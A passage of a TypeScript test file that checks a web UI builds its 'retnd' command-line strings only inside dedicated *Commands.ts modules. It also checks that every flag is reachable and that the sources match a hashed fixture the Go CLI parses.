        expect(typeof modules[module]?.[name], `${module}.${name} is exempt in NOT_TWINS and no longer exported`).toBe("function");
      }
    }
  });

  it("builds no twin outside a *Commands.ts module", () => {
    const verbs = verbsIn(mainGo);
    expect(verbs).toContain("recover");
    const found: string[] = [];
    const allowedSeen = new Set<string>();
    for (const [path, src] of Object.entries(everySource)) {
      const file = path.replace(/^\.\.\//, "");
      if (/\.test\.tsx?$/.test(file) || file.startsWith("test/") || /Commands\.ts$/.test(file) || file.startsWith("api/generated/")) continue;
      for (const twin of inlineTwins(src, verbs)) {
        const allowed = Object.keys(INLINE_ALLOWED).find((k) => k.startsWith(file + ": ") && twin.startsWith(k.slice(file.length + 2)));
        if (allowed) {
          allowedSeen.add(allowed);
          continue;
        }
        found.push(file + ": " + twin);
      }
    }
    expect(found, "a retnd line built outside a twin module, so nothing parses it. Move it into a *Commands.ts module as a named builder").toEqual([]);
    expect(Object.keys(INLINE_ALLOWED).filter((k) => !allowedSeen.has(k)), "INLINE_ALLOWED names a literal that is gone").toEqual([]);
  });

  it("would notice an inline twin (the control)", () => {
    expect(inlineTwins(`const x = <CommandEcho command={"retnd recover " + id + " --to <d>"} />;`, ["recover"])).toEqual(["retnd recover "]);
    expect(inlineTwins(`// "retnd recover x" in a comment\nconst y = "retnd could not answer";`, ["recover"])).toEqual([]);
    expect(inlineTwins(`const z = recoveryTestCommand(facts.setId) + " --artifact " + id;`, ["recovery-test"])).toEqual(["recoveryTestCommand(...) + ..."]);
  });

  it("reaches every flag each module spells", () => {
    const twins = everyTwin();
    for (const [module, src] of Object.entries(sources)) {
      const lines = twins.filter((t) => t.module === module).map((t) => t.line);
      expect(unreachedFlags(src, lines), `${module} spells these flags and no case reaches them, so nothing parses them`).toEqual([]);
    }
  });

  it("would notice a flag only an unreached branch prints (the control)", () => {
    const src = `export function a(t: string) { return t === "sftp" ? "retnd medium add --no-such-flag" : "retnd medium add --type s3"; }`;
    expect(unreachedFlags(src, ["retnd medium add --type s3"])).toEqual(["--no-such-flag"]);
  });

  it("matches the fixture core/cmd/retnd parses", async () => {
    const hashed: Array<{ path: string; sha256: string }> = [];
    for (const module of Object.keys(sources).sort()) {
      hashed.push({ path: "ui/shared/src/" + module + ".ts", sha256: await sha256(sources[module]) });
    }
    hashed.push({ path: "ui/shared/src/test/cliTwins.test.ts", sha256: await sha256(thisFile) });
    const fixture = {
      about: "Every line the browser's twin modules print, for the inputs in ui/shared/src/test/cliTwins.test.ts. core/cmd/retnd's TestEveryUITwinParses runs each through the dispatcher and checks the sources below still hash the same. Re-pin with: " + REPIN,
      sources: hashed,
      twins: everyTwin()
    };
    await expect(JSON.stringify(fixture, null, 2) + "\n").toMatchFileSnapshot(FIXTURE);
  });
});
